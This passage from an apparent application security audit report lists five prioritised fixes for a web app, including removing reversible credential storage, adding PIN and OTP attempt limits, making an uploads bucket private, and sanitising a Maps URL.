- **Vercel Firewall / `X-Forwarded-For` stripping:** Whether `x-forwarded-for` is trusted/overwritten at the edge before `getClientIp()` reads it.

---

## 7. Top-5 Fix-First Priorities

1. **Remove `passwordEnc` & `portalPinEnc`** (F-APPSEC-001) — eliminate reversible credential storage and plaintext password endpoints.
2. **Enforce `trade_dealer_unlocked` server-side + fix `portal-pin` setup overwrite + hide prices in Display `/api/catalog/search`** (F-APPSEC-002) + **add 5-try Portal PIN lockout** (F-APPSEC-004).
3. **Make `trade-uploads` bucket private with signed URLs** and remove local-disk fallback in prod (F-APPSEC-003).
4. **Sanitize `googleMapsUrl` to `https:` Google Maps domains only** (F-APPSEC-005).
5. **Make OTP 5-try cap atomic (`updateMany` with `lt: 5`)** and use `verifyOtpCode` in `return-pickup` (F-APPSEC-007), plus **isolate portal cookies** (F-APPSEC-006).
